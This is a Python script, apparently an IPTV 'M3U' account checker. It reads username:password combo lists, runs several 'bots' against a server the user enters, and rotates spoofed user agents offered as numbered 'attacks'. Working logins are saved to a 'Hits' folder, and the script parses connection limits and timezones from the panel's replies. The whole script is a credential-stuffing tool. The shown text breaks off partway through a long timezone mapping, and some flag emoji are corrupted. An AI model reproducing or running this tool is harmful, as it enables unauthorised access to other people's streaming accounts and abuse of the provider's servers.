# -*- coding: utf-8 -*-
import datetime
import os
import pathlib
import re
import threading
import time
import json, sys, re
import random
from pathlib import Path
import pip
from playsound import playsound
def clear():
	os.system('cls' if os.name == 'nt' else 'clear')


try:
	import requests
	import urllib3
except ModuleNotFoundError:
	clear()
	print(f'[Requests] Modul wird geladen... \n')
	pip.main(['install', 'requests'])
	print(f'\n[Requests] Modul wurde geladen... \n')
	import requests
	import urllib3

try:
	import flag
except ModuleNotFoundError:
	clear()
	print(f'[Emoji Flags] Modul Yükleniyor...  \n')
	pip.main(['install', 'emoji-country-flag'])
	print(f'[Emoji Flags] Modul Yüklendi  \n')
	import flag

import logging
from requests.packages.urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.util.ssl_.DEFAULT_CIPHERS = 'TLS_AES_128_GCM_SHA256:TLS_CHACHA20_POLY1305_SHA256:TLS_AES_256_GCM_SHA384:TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256:TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256:TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305_SHA256:TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256:TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384:TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384:TLS_ECDHE_ECDSA_WITH_AES_256_CBC_SHA:TLS_ECDHE_ECDSA_WITH_AES_128_CBC_SHA:TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA:TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA:TLS_RSA_WITH_AES_128_GCM_SHA256:TLS_RSA_WITH_AES_256_GCM_SHA384:TLS_RSA_WITH_AES_128_CBC_SHA:TLS_RSA_WITH_AES_256_CBC_SHA:TLS_RSA_WITH_3DES_EDE_CBC_SHA:TLS13-CHACHA20-POLY1305-SHA256:TLS13-AES-128-GCM-SHA256:TLS13-AES-256-GCM-SHA384:ECDHE:!COMP'
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
logging.captureWarnings(True)

try:
	import cfscrape  # pyright: ignore[reportMissingImports]

	sesq = requests.Session()
	ses = cfscrape.create_scraper(sess=sesq)
except ModuleNotFoundError:
	ses = requests.Session()

try:
	import androidhelper as sl4a  # pyright: ignore[reportMissingImports]
	ad = sl4a.Android()
except:pass

def banner():
	clear()
	print(f'''\x1b[0m\n  \x1b[0;30;103m   M3U-Max-Black-Edition-by-ALESS\x1b[0m\n ''')

import random

user_agents = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0',
    'Mozilla/5.0 (Linux; Android 8.0.0; Pixel 2 Build/OPD3.170816.012) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Mobile Safari/537.36',
    'VLC/3.0.8 LibVLC/3.0.8',
    'Lavf58.20.100',
    'stagefright/1.2 (Linux;Android 5.0)',
    'AppleCoreMedia/1.0.0.17C54 (Apple TV; U; CPU OS 13_3 like Mac OS X; de_de)',
    'Movian/5.0.488 (Linux; 4.4.0-59-generic; x86_64) CE-4300'
]

def get_random_user_agent():
    return random.choice(user_agents)

global current_time
global hora_ini
global time_
time_ = time.localtime()
current_time = time.strftime('%H:%M:%S', time_)
#hora_ini = time.strftime('%H:%M ● %d.%m.%Y', time_)
date_ini = time.strftime('%d.%m.%Y')
pattern = "(^\S{2,}:\S{2,}$)|(^.*?(\n|$))"
clear()
say = 0
hit = 0
bul = 0
cpm = 1

clear()
banner()
combodosya = ''
say = 0
dsy = ''

import os

if os.name == 'posix': 
    hits_dir = '/sdcard/Hits/aless'
    combo_dir = '/sdcard/combo/'
elif os.name == 'nt': 
    hits_dir = '/sdcard/Hits/aless'
    combo_dir = '/sdcard/combo/'
else:
    raise Exception("Das Betriebssystem wird nicht unterstützt")

# Erstellen Sie die Verzeichnisse, wenn sie nicht existieren
os.makedirs(hits_dir, exist_ok=True)
os.makedirs(combo_dir, exist_ok=True)


print("\033[1;32m┌───────────────────────────────\033[0m")  
for files in os.listdir(combo_dir):
	if files.endswith('.txt'):
		say += 1
		with open(os.path.join(combo_dir, files), 'r', encoding='utf-8-sig') as combo_file:			
			pass  
		print(f"\033[1;32m│\033[0m \033[1;33m{say} = {files}\033[0m")  
 
print("\033[1;32m└───────────────────────────────\033[0m")  

combo_num = str(input(f'\033[1;33m  Elige Tu Combo = \033[0m'))  

for i, files in enumerate(os.listdir(combo_dir)):
	if files.endswith('.txt') and str(combo_num) == str(i + 1):
		dosya = os.path.join(combo_dir, files)
		break

say = 0

combodosya=dosya
comboc=open(dosya, 'r', encoding='utf-8-sig')
combototLen=comboc.readlines()
combouz=(len(combototLen))

clear()
banner()
print("\033[1;32m┌───────────────────────────────\033[0m")  # Grüner fetter Rahmen
print(f'''\033[1;32m│\033[0m \033[1;33mBots sugeridos = 3
\033[1;32m│\033[0m \033[1;33mElige entre 1 y 30 Bots 
\033[1;32m│\033[0m \033[1;33mMULTI-BOT\033[0m''')
print("\033[1;32m└───────────────────────────────\033[0m")  # Grüner fetter Rahmen
num_bots=input(f'\033[1;33m  Respuesta = \033[0m')
if num_bots=='':
	num_bots=3

clear()
banner()
print("\033[1;32m┌───────────────────────────────\033[0m")  # Grüner fetter Rahmen
print(f'''\033[1;32m│\033[0m \033[1;33mServidor y Puerto Info (Servidor:Puerto)	
\033[1;32m│\033[0m \033[1;33m   
\033[1;32m│\033[0m \033[1;33mEscribe el nombre del servidor\033[0m''')
print("\033[1;32m└───────────────────────────────\033[0m")  # Grüner fetter Rahmen
panel = input(f'\033[1;33m  Servidor = \033[0m')
if panel=='':
	print(f'No escribiste el nombre del servidor, Te fuiste...')
	exit()

panel = panel.replace("http://","")
panel = panel.replace("/c","")
panel = panel.replace("/","")
portal = panel
fx = portal.replace(':','_')

dosya=dosya.replace('/sdcard/combo/', '')
dosya=dosya.replace('.txt', '')
dosy=dosya
dosyaaa=dosy.replace('/', '')

clear()
banner()
print("\033[1;32m┌───────────────────────────────\033[0m")  # Grüner fetter Rahmen
print(f'''\033[1;32m│\033[0m \033[1;33mIncluir lista de categorias?
\033[1;32m│
\033[1;32m│\033[0m \033[1;33m1 = Info + Categorias en Vivo
\033[1;32m│\033[0m \033[1;33m2 = Todo (ɪɴғᴏ+ʟɪᴠᴇ+ᴠᴏᴅ+sᴇʀɪᴇs)
\033[1;32m│\033[0m \033[1;33m3 = Nada (Solo imformacion del servidor)\033[0m''')
print("\033[1;32m└───────────────────────────────\033[0m")  # Grüner fetter Rahmen
kanall = input(f'\033[1;33m  Respuesta = \033[0m')
if kanall=='':
	kanall = 1

if kanall=='1':
	categori='Lɪᴠᴇ ᴏɴʟʏ'
if kanall=='2':
	categori='Aʟʟ (ɪɴғᴏ+ʟɪᴠᴇ+ᴠᴏᴅ+sᴇʀɪᴇs)'
if kanall=='3':
	categori='No cᴀᴛᴇɢᴏʀɪᴇs'	

clear()
banner()
print("\033[1;32m┌───────────────────────────────\033[0m")  # Grüner fetter Rahmen
print(f'''\033[1;32m│\033[0m \033[1;33mStandard = Mr.Black     
\033[1;32m│\033[0m \033[1;33mEscribe Tu Nombre\033[0m''')
print("\033[1;32m└───────────────────────────────\033[0m")  # Grüner fetter Rahmen
nick = input(f'\033[1;33m  Nombre = \033[0m')
if nick=='':
	nick='Mr.Black'

clear()
banner()
print("\033[1;32m┌───────────────────────────────\033[0m")  # Green bold frame
print(f'''\033[1;32m│\033[0m \033[1;33mElige Tu Ataque!
\033[1;32m│
\033[1;32m│\033[0m \033[1;33m1  = Mozilla/Windows
\033[1;32m│\033[0m \033[1;33m2  = Mozilla/Linux
\033[1;32m│\033[0m \033[1;33m3  = Mozilla/Playstation
\033[1;32m│\033[0m \033[1;33m4  = Android 13
\033[1;32m│\033[0m \033[1;33m5  = Android 10
\033[1;32m│\033[0m \033[1;33m6  = Safari
\033[1;32m│\033[0m \033[1;33m7  = Aplle-TV
\033[1;32m│\033[0m \033[1;33m8  = OKHTTP
\033[1;32m│\033[0m \033[1;33m9  = VLC
\033[1;32m│\033[0m \033[1;33m10 = Lavf
\033[1;32m│\033[0m \033[1;33m11 = Stagefright
\033[1;32m│\033[0m \033[1;33m12 = AppleCoreMedia
\033[1;32m│\033[0m \033[1;33m13 = Movian\033[0m
\033[1;32m│\033[0m \033[1;33m14 = Rotierend\033[0m''')
print("\033[1;32m└───────────────────────────────\033[0m")  # Green bold frame
attack = input(f'\033[1;33m  Respuesta = \033[0m')
if attack=='':
	atackX = 1
	atackX = f'Sɪᴍᴘʟᴇ-Aᴛᴛᴀcᴋ'

if attack=='1':
    atackX = f'Sɪᴍᴘʟᴇ-Aᴛᴛᴀcᴋ'
    authorX = f'Mᴏᴢɪʟʟᴀ'
    authorc = f'-Aᴜᴛᴏ➚⁽ᶜˡᵒᵘᵈ²⁾'
    agentx = f'CʟᴏᴜᴅFʟᴀʀᴇ-Aɢᴇɴᴛ'
    HEADERd = {
    'content-type': 'application/json; charset=UTF-8', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.3', 'Host': portal, 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'
    }
if attack=='2':
	atackX = f'Uʟᴛʀᴀ-Aᴛᴛᴀcᴋ'
	authorX = f'Xꜱᴇʀɪᴇꜱ'
	authorc = f'-Aᴜᴛᴏ➚⁽ᵁᴸᵀᴿᴬ⁾'
	agentx = f'Uʟᴛʀᴀ-Sᴇʀɪᴇꜱ-Aɢᴇɴᴛ'
	HEADERd = {
	'content-type': 'application/json; charset=UTF-8', 'User-Agent': '(Mozilla/5.0 (Linux; Android 9; ANE-LX3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.91 Mobile Safari/537.36)', 'Host': portal, 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'
    }
if attack=='3':
	atackX = f'Bᴏx-Sᴛᴀᴛ-Aᴛᴛᴀcᴋ'
	authorX = f'Cʜʀᴏᴍᴇ'
	authorc = f'-Aᴜᴛᴏ➚⁽ᴬᵗᵗᵃᶜᵏ⁾'
	agentx = f'Cʜʀᴏᴍᴇ-Bᴏx-Aɢᴇɴᴛ'
	HEADERd = {
    'content-type': 'application/json; charset=UTF-8', 'User-Agent': 'Mozilla/5.0 (PlayStation Vita 3.61) AppleWebKit/537.73 (KHTML, like Gecko) Silk/3.2', 'Host': portal, 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'
    }
if attack=='4':
	atackX = f'Bᴏᴏꜱᴛ-Aᴛᴛᴀcᴋ'
	authorX = f'Dᴀʟᴠɪᴋ'
	authorc = f'-Aᴜᴛᴏ➚⁽ᴮᵒᵒˢᵗ⁾'
	agentx = f'BᴏxRᴏᴋᴜ-Aɢᴇɴᴛ'
	HEADERd = {
    'content-type': 'application/json; charset=UTF-8', 'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 13; M2102J20SG Build/TKQ1.221013.002)', 'Host': portal, 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'
    }
if attack=='5':
	atackX = f'Bʟᴜᴇ-Aᴛᴛᴀcᴋ'
	authorX = f'Gᴇᴄᴋᴏ'
	authorc = f'-Aᴜᴛᴏ➚⁽ᶜˡᵒᵘᵈ⁾'
	agentx = f'Cᴜsᴛᴏᴍ-Aɢᴇɴᴛ-ᴍᴀx'
	HEADERd = {
    'content-type': 'application/json; charset=UTF-8', 'User-Agent': 'Mozilla/5.0 (Linux; Android 10; SM-G975U) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/88.0.4324.181 Mobile Safari/537.36', 'Host': portal, 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'
    }
if attack=='6':
	atackX = f'Gʟᴇ-ɴᴇxBᴏx-Aᴛᴛᴀcᴋ'
	authorX = f'Mᴏᴢ-s64'
	authorc = f'-Aᴜᴛᴏ➚⁽ᵁᴸᵀᴿᴬ²⁾'
	agentx = f'Cʜʀᴏᴍᴇ-ʜᴛᴛᴘs-Aɢᴇɴᴛ'
	HEADERd = {
    'content-type': 'application/json; charset=UTF-8', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36', 'Host': portal, 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'
    }
if attack=='7':
	atackX = f'Aᴘᴘʟᴇ-6ᴛʜ-4ᴋ-Aᴛᴛᴀcᴋ'
	authorX = f'Aᴘᴘʟᴇ'
	authorc = f'-Aᴜᴛᴏ➚⁽ᴬᵗᵗᵃᶜᵏ²⁾'
	agentx = f'xBᴏx-Sᴇʀɪᴇꜱ-Aɢᴇɴᴛ'
	HEADERd = {
    'content-type': 'application/json; charset=UTF-8', 'User-Agent': 'AppleTV11,1/11.1', 'Host': portal, 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'
    }
    
if attack=='8':
	atackX = f'Sᴛʀᴇᴀᴍɪɴɢ-Aᴛᴛᴀcᴋ'
	authorX = f'Pʟᴀʏᴇʀ'
	authorc = f'-Aᴜᴛᴏ➚⁽ᴬᵗᵗᵃᶜᵏ³⁾'
	agentx = f'Oᴋʜᴛᴛᴘ-Aɢᴇɴᴛ'
	HEADERd = {
    'content-type': 'application/json; charset=UTF-8', 'User-Agent': 'okhttp/4.9.0', 'Host': portal, 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'
    }    

if attack=='9':
	atackX = f'VLC-Aᴛᴛᴀcᴋ'
	authorX = f'VLC'
	authorc = f'-Aᴜᴛᴏ➚⁽VLC⁾'
	agentx = f'VLC-Aɢᴇɴᴛ'
	HEADERd = {
	'content-type': 'application/json; charset=UTF-8', 'User-Agent': 'VLC/3.0.8 LibVLC/3.0.8', 'Host': portal, 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'
	}

if attack=='10':
	atackX = f'Lavf-Aᴛᴛᴀcᴋ'
	authorX = f'Lavf'
	authorc = f'-Aᴜᴛᴏ➚⁽Lavf⁾'
	agentx = f'Lavf-Aɢᴇɴᴛ'
	HEADERd = {
	'content-type': 'application/json; charset=UTF-8', 'User-Agent': 'Lavf58.20.100', 'Host': portal, 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'
	}

if attack=='11':
	atackX = f'Stagefright-Aᴛᴛᴀcᴋ'
	authorX = f'Stagefright'
	authorc = f'-Aᴜᴛᴏ➚⁽Stagefright⁾'
	agentx = f'Stagefright-Aɢᴇɴᴛ'
	HEADERd = {
	'content-type': 'application/json; charset=UTF-8', 'User-Agent': 'stagefright/1.2 (Linux;Android 5.0)', 'Host': portal, 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'
	}

if attack=='12':
	atackX = f'AppleCoreMedia-Aᴛᴛᴀcᴋ'
	authorX = f'AppleCoreMedia'
	authorc = f'-Aᴜᴛᴏ➚⁽AppleCoreMedia⁾'
	agentx = f'AppleCoreMedia-Aɢᴇɴᴛ'
	HEADERd = {
	'content-type': 'application/json; charset=UTF-8', 'User-Agent': 'AppleCoreMedia/1.0.0.17C54 (Apple TV; U; CPU OS 13_3 like Mac OS X; de_de)', 'Host': portal, 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'
	}

if attack=='13':
	atackX = f'Movian-Aᴛᴛᴀcᴋ'
	authorX = f'Movian'
	authorc = f'-Aᴜᴛᴏ➚⁽Movian⁾'
	agentx = f'Movian-Aɢᴇɴᴛ'
	HEADERd = {
	'content-type': 'application/json; charset=UTF-8', 'User-Agent': 'Movian/5.0.488 (Linux; 4.4.0-59-generic; x86_64) CE-4300', 'Host': portal, 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'
	}

if attack=='14':
	atackX = f'Rotierend'
	authorX = f'Rotierend'
	authorc = f'-Aᴜᴛᴏ➚⁽Rotierend⁾'
	agentx = f'Rotierender-Aɢᴇɴᴛ'
	HEADERd = {
		'content-type': 'application/json; charset=UTF-8', 
		'User-Agent': get_random_user_agent(), 
		'Host': portal, 
		'Connection': 'Keep-Alive', 
		'Accept-Encoding': 'gzip'
	}
print("\033[1;32m┌───────────────────────────────\033[0m")  # Green bold frame
print(f'''\033[1;32m│\033[0m \033[1;33m Ultimo chequeo antes de escanear....
\033[1;32m│
\033[1;32m│\033[0m \033[1;33m Combo =\033[1;31m {dosyaaa}
\033[1;32m│\033[0m \033[1;33m Bots  =\033[1;31m {num_bots} Bot(s)
\033[1;32m│\033[0m \033[1;33m Servidor=\033[1;31m http://{panel}
\033[1;32m│\033[0m \033[1;33m Ataque=\033[1;31m {atackX}
\033[1;32m│\033[0m \033[1;33m Categoria=\033[1;31m {categori}
\033[1;32m│\033[0m \033[1;33m Nombre  =\033[1;31m {nick}\033[0m
\033[1;32m│\033[0m \033[1;33m   ''')
print("\033[1;32m└───────────────────────────────\033[0m")  # Green bold frame
config = input(f'\033[1;33mTodo Bien? entonces da ENTER = \033[0m')
if config=='s':
	clear()
	banner()
	print(' bye bye ')
	exit()

clear()
banner()
print(f'            Espera un minuto...\n   Comprobaremos todo de nuevo!')
time.sleep(2)

import os
import platform

# Überprüfen Sie die Plattform
if platform.system() == "Windows":
	hits = '/sdcard/Hits/aless'
else:  # Android und andere Unix-basierte Systeme
	hits = '/sdcard/Hits/aless'

if not os.path.exists(hits):
	os.mkdir(hits)
Dosyab =hits+"m3u@"+fx+"("+nick+").txt"

def yaz(hits):
	dosya = open(Dosyab, 'a+', encoding = 'utf-8')
	dosya.write(hits)
	dosya.close()

hitz = 0

def onay(veri,user,pas):
	global hitz, hitr

#	playsound('./sounds/DoomChaingun.mp3')
	file = pathlib.Path()
	try:
		if file.exists():
			ad.mediaPlay()
	except:pass
				
	acon=""
	message=""
	acon=veri.split('active_cons":')[1].split(',')[0].replace('"',"")
	mcon=veri.split('max_connections":')[1].split(',')[0].replace('"',"")
	timezone=veri.split('timezone":"')[1]
	timezone=timezone.split('",')[0]
	timezone=timezone.split('"}')[0]	
	timezone=timezone.replace("\/","/")
	timezone=timezone.replace('UTC', 'Universal Time Coordinated 🌍')
	timezone=timezone.replace('Europe/Andorra', 'Europe Andorra 🇦🇩')
	timezone=timezone.replace('Asia/Dubai', 'Asia Dubai United Arab Emirates 🇦🇪')
	timezone=timezone.replace('Asia/Kabul', 'Asia Kabul Afghanistan 🇦🇫')
	timezone=timezone.replace('America/Antigua', 'America Antigua and Barbuda 🇦🇬')
	timezone=timezone.replace('America/Anguilla', 'America Anguilla 🇦🇮')
	timezone=timezone.replace('Europe/Tirane', 'Europe Tirane Albania 🇦🇱')
	timezone=timezone.replace('Asia/Yerevan', 'Asia Yerevan Armenia 🇦🇲')
	timezone=timezone.replace('Africa/Luanda', 'Africa Luanda Angola 🇦🇴')
	timezone=timezone.replace('Antarctica/McMurdo', 'Antarctica McMurdo 🇦🇶')
	timezone=timezone.replace('Antarctica/South_Pole', 'Antarctica South Pole 🇦🇶')
	timezone=timezone.replace('America/Argentina/Buenos_Aires', 'America Buenos Aires Argentina 🇦🇷')
	timezone=timezone.replace('America/Argentina/Cordoba', 'America Cordoba Argentina 🇦🇷')
	timezone=timezone.replace('America/Argentina/Salta', 'America Salta Argentina 🇦🇷')
	timezone=timezone.replace('America/Argentina/Jujuy', 'America Jujuy Argentina 🇦🇷')
	timezone=timezone.replace('America/Argentina/Tucuman', 'America Tucuman Argentina 🇦🇷')
	timezone=timezone.replace('America/Argentina/Catamarca', 'America Catamarca Argentina 🇦🇷')
	timezone=timezone.replace('America/Argentina/La_Rioja', 'America La Rioja Argentina 🇦🇷')
	timezone=timezone.replace('America/Argentina/San_Juan', 'America San Juan Argentina 🇦🇷')
	timezone=timezone.replace('America/Argentina/Mendoza', 'America Mendoza Argentina 🇦🇷')
	timezone=timezone.replace('America/Argentina/San_Luis', 'America San Luis Argentina 🇦🇷')
	timezone=timezone.replace('America/Argentina/Rio_Gallegos', 'America Rio Gallegos Argentina 🇦🇷')
	timezone=timezone.replace('America/Argentina/Ushuaia', 'America Ushuaia Argentina 🇦🇷')		
	timezone=timezone.replace('Europe/Vienna', 'Europe Vienna Austria 🇦🇹')
	timezone=timezone.replace('Australia/Lord_Howe', 'Australia Lord Howe Australia 🇦🇺')
	timezone=timezone.replace('Australia/Hobart', 'Australia Hobart Australia 🇦🇺')
	timezone=timezone.replace('Australia/Currie', 'Australia Currie Australia 🇦??')
	timezone=timezone.replace('Australia/Melbourne', 'Australia Melbourne Australia 🇦🇺')
	timezone=timezone.replace('Australia/Sydney', 'Australia Sydney Australia 🇦🇺')
	timezone=timezone.replace('Australia/Broken_Hill', 'Australia Broken Hill Australia 🇦🇺')
	timezone=timezone.replace('Australia/Brisbane', 'Australia Brisbane Australia 🇦🇺')
	timezone=timezone.replace('Australia/Lindeman', 'Australia Lindeman Australia 🇦🇺')
	timezone=timezone.replace('Australia/Adelaide', 'Australia Adelaide Australia 🇦🇺')
	timezone=timezone.replace('Australia/Lindeman', 'Australia Lindeman Australia 🇦??')
	timezone=timezone.replace('Australia/Adelaide', 'Australia Adelaide Australia 🇦🇺')
	timezone=timezone.replace('Australia/Darwin', 'Australia Darwin Australia 🇦🇺')
	timezone=timezone.replace('Australia/Perth', 'Australia Perth Australia 🇦🇺')
	timezone=timezone.replace('Australia/Eucla', 'Australia Eucla Australia 🇦🇺')	
	timezone=timezone.replace('America/Aruba', 'America Aruba 🇦🇼')
	timezone=timezone.replace('Europe/Mariehamn', 'Europe Mariehamn Åland Islands 🇦🇽')
	timezone=timezone.replace('Asia/Baku', 'Asia Baku Azerbaijan 🇦🇿')
	timezone=timezone.replace('Europe/Sarajevo', 'Europe Sarajevo Bosnia and Herzegovina 🇧🇦')
	timezone=timezone.replace('America/Barbados', 'America Barbados 🇧🇧')
	timezone=timezone.replace('Asia/Dhaka', 'Asia Dhaka Bangladesh 🇧🇩')
	timezone=timezone.replace('Europe/Brussels', 'Europe Brussels Belgium 🇧🇪')
	timezone=timezone.replace('Africa/Ouagadougou', 'Africa Ouagadougou Burkina Faso 🇧🇫')
	timezone=timezone.replace('Europe/Sofia', 'Europe Sofia Bulgaria 🇧🇬')
	timezone=timezone.replace('Asia/Bahrain', 'Asia Bahrain 🇧🇾')
	timezone=timezone.replace('Africa/Bujumbura', 'Africa Bujumbura Burundi 🇧🇮')
	timezone=timezone.replace('Africa/Porto', 'Africa Porto-Novo Benin 🇧🇯')
	timezone=timezone.replace('America/St_Barthelemy', 'America Saint Barthélemy 🇧🇱')
	timezone=timezone.replace('Atlantic/Bermuda', 'Atlantic Bermuda 🇧🇲')
	timezone=timezone.replace('Asia/Brunei', 'Asia Brunei 🇧🇳')
	timezone=timezone.replace('America/La_Paz', 'America La Paz Bolivia 🇧🇴')
	timezone=timezone.replace('America/Kralendijk', 'America Kralendijk Bonaire 🇧🇶')
	timezone=timezone.replace('America/Bahia', 'America Bahia Brazil 🇧🇷')
	timezone=timezone.replace('America/Manaus', 'America Manaus Brazil 🇧🇷')																																										
	timezone=timezone.replace('America/Belem', 'America Belém Brazil 🇧🇷')	
	timezone=timezone.replace('America/Sao_Paulo', 'America São Paulo Brazil 🇧🇷')
	timezone=timezone.replace('America/Noronha', 'America Noronha Brazil 🇧🇷')
	timezone=timezone.replace('America/Fortaleza', 'America Fortaleza Brazil 🇧🇷')
	timezone=timezone.replace('America/Recife', 'America Recife Brazil 🇧🇷')
	timezone=timezone.replace('America/Araguaina', 'America Araguaína Brazil 🇧🇷')
	timezone=timezone.replace('America/Maceio', 'America Maceió Brazil 🇧🇷')
	timezone=timezone.replace('America/Campo_Grande', 'America Campo Grande Brazil 🇧🇷')
	timezone=timezone.replace('America/Cuiaba', 'America Cuiabá Brazil 🇧🇷')
	timezone=timezone.replace('America/Santarem', 'America Santarém Brazil 🇧🇷')
	timezone=timezone.replace('America/Porto_Velho', 'America Porto Velho Brazil 🇧🇷')
	timezone=timezone.replace('America/Boa_Vista', 'America Boa Vista Brazil 🇧🇷')
	timezone=timezone.replace('America/Eirunepe', 'America Eirunepé Brazil 🇧🇷')
	timezone=timezone.replace('America/Rio_Branco', 'America Rio Branco Brazil 🇧🇷')		
	timezone=timezone.replace('America/Nassau', 'America Nassau Bahamas 🇧🇸')
	timezone=timezone.replace('Asia/Thimphu', 'Asia Thimphu Bhutan 🇧🇹')
	timezone=timezone.replace('Africa/Gaborone', 'Africa Gaborone Botswana 🇧🇼')
	timezone=timezone.replace('Europe/Minsk', 'Europe Minsk Belarus 🇧🇾')
	timezone=timezone.replace('America/Belize', 'America Belize 🇧🇿')
	timezone=timezone.replace('America/St_Johns', 'America Saint Johns Antigua and Barbuda 🇦🇬')
	timezone=timezone.replace('America/Halifax', 'America Halifax Canada 🇨🇦')
	timezone=timezone.replace('America/Glace_Bay', 'America Glace Bay Canada 🇨🇦')
	timezone=timezone.replace('America/Moncton', 'America Moncton Canada 🇨🇦')
	timezone=timezone.replace('America/Goose_Bay', 'America Goose Bay Canada 🇨🇦')
	timezone=timezone.replace('America/Blanc', 'America Blanc Canada 🇨🇦')
	timezone=timezone.replace('America/Montreal', 'America Montreal Canada 🇨🇦')
	timezone=timezone.replace('America/Toronto', 'America Toronto Canada 🇨🇦')
	timezone=timezone.replace('America/Nipigon', 'America Nipigon Canada 🇨🇦')
	timezone=timezone.replace('America/Thunder_Bay', 'America Thunder Bay Canada 🇨🇦')
	timezone=timezone.replace('America/Iqaluit', 'America Iqaluit Canada 🇨🇦')
	timezone=timezone.replace('America/Pangnirtung', 'America Pangnirtung Canada 🇨🇦')
	timezone=timezone.replace('America/Resolute', 'America Resolute Canada 🇨🇦')	
	timezone=timezone.replace('America/Atikokan', 'America Atikokan Canada 🇨🇦')
	timezone=timezone.replace('America/Rankin_Inlet', 'America Rankin Inlet Canada 🇨🇦')
	timezone=timezone.replace('America/Winnipeg', 'America Winnipeg Canada 🇨🇦')
	timezone=timezone.replace('America/Rainy_River', 'America Rainy River Canada 🇨🇦')
	timezone=timezone.replace('America/Regina', 'America Regina Canada 🇨🇦')
	timezone=timezone.replace('America/Swift_Current', 'America Swift Current Canada 🇨🇦')
	timezone=timezone.replace('America/Edmonton', 'America Edmonton Canada 🇨🇦')
	timezone=timezone.replace('America/Cambridge_Bay', 'America Cambridge Bay Canada 🇨🇦')
	timezone=timezone.replace('America/Yellowknife', 'America Yellowknife Canada 🇨🇦')
	timezone=timezone.replace('America/Inuvik', 'America Inuvik Canada 🇨🇦')
	timezone=timezone.replace('America/Creston', 'America Creston Canada 🇨🇦')
	timezone=timezone.replace('America/Dawson_Creek', 'America Dawson Creek Canada 🇨🇦')
	timezone=timezone.replace('America/Vancouver', 'America Vancouver Canada 🇨🇦')
	timezone=timezone.replace('America/Whitehorse', 'America Whitehorse Canada 🇨🇦')
	timezone=timezone.replace('America/Dawson', 'America Dawson Canada 🇨🇦')			
	timezone=timezone.replace('Indian/Cocos', 'Indian Cocos Islands 🇨🇨')
	timezone=timezone.replace('Africa/Kinshasa', 'Africa KinshasaDemocratic Republic of the Congo 🇨🇩')
	timezone=timezone.replace('Africa/Lubumbashi', 'Africa LubumbashiDemocratic Republic of the Congo 🇨🇩')
	timezone=timezone.replace('Africa/Bangui', 'Africa Bangui Central African Republic 🇨🇫')
	timezone=timezone.replace('Europe/Zurich', 'Europe Zurich Switzerland 🇨🇭')
	timezone=timezone.replace('Africa/Abidjan', "Africa Abidjan Côte d'Ivoire 🇨🇮")
	timezone=timezone.replace('Pacific/Rarotonga', 'Pacific Rarotonga Cook Islands 🇨🇰')
	timezone=timezone.replace('America/Santiago', 'America Santiago Chile 🇨🇱')
	timezone=timezone.replace('Pacific/Easter', 'Pacific Easter Island Chile 🇨🇱')
	timezone=timezone.replace('Africa/Douala', 'Africa Douala Cameroon 🇨🇲')
	timezone=timezone.replace('Asia/Shanghai', 'Asia Shanghai China 🇨🇳 ')
	timezone=timezone.replace('Asia/Harbin', 'Asia Harbin China 🇨🇳 ')
	timezone=timezone.replace('Asia/Chongqing', 'Asia Chongqing China 🇨🇳 ')
	timezone=timezone.replace('Asia/Urumqi', 'Asia Urumqi China 🇨🇳 ')
	timezone=timezone.replace('Asia/Kashgar', 'Asia Kashgar China 🇨🇳 ')
	timezone=timezone.replace('America/Bogota', 'America Bogota Colombia 🇨🇴')
	timezone=timezone.replace('America/Costa_Rica', 'America Costa Rica 🇨🇷')
	timezone=timezone.replace('America/Havana', 'America Havana Cuba 🇨🇺')
	timezone=timezone.replace('Atlantic/Cape_Verde', 'Atlantic Cape Verde 🇨🇻')
	timezone=timezone.replace('America/Curacao', 'America Curacao 🇨🇼')
	timezone=timezone.replace('Indian/Christmas', 'Indian Christmas Island 🇨🇽')
	timezone=timezone.replace('Asia/Nicosia', 'Asia Nicosia Cyprus 🇨🇾')
	timezone=timezone.replace('Europe/Prague', 'Europe Prague Czech Republic 🇨🇿')
	timezone=timezone.replace('Europe/Berlin', 'Europe Berlin Germany 🇩🇪')
	timezone=timezone.replace('Africa/Djibouti', 'Africa Djibouti 🇩🇯')
	timezone=timezone.replace('Europe/Copenhagen', 'Europe Copenhagen Denmark 🇩🇰')
	timezone=timezone.replace('America/Dominica', 'America Dominica 🇩🇲')
	timezone=timezone.replace('America/Santo_Domingo', 'America Santo Domingo Dominican Republic 🇩🇴')
	timezone=timezone.replace('Africa/Algiers', 'Africa Algiers Algeria 🇩🇿')
	timezone=timezone.replace('America/Guayaquil', 'America Guayaquil Ecuador 🇪🇨')
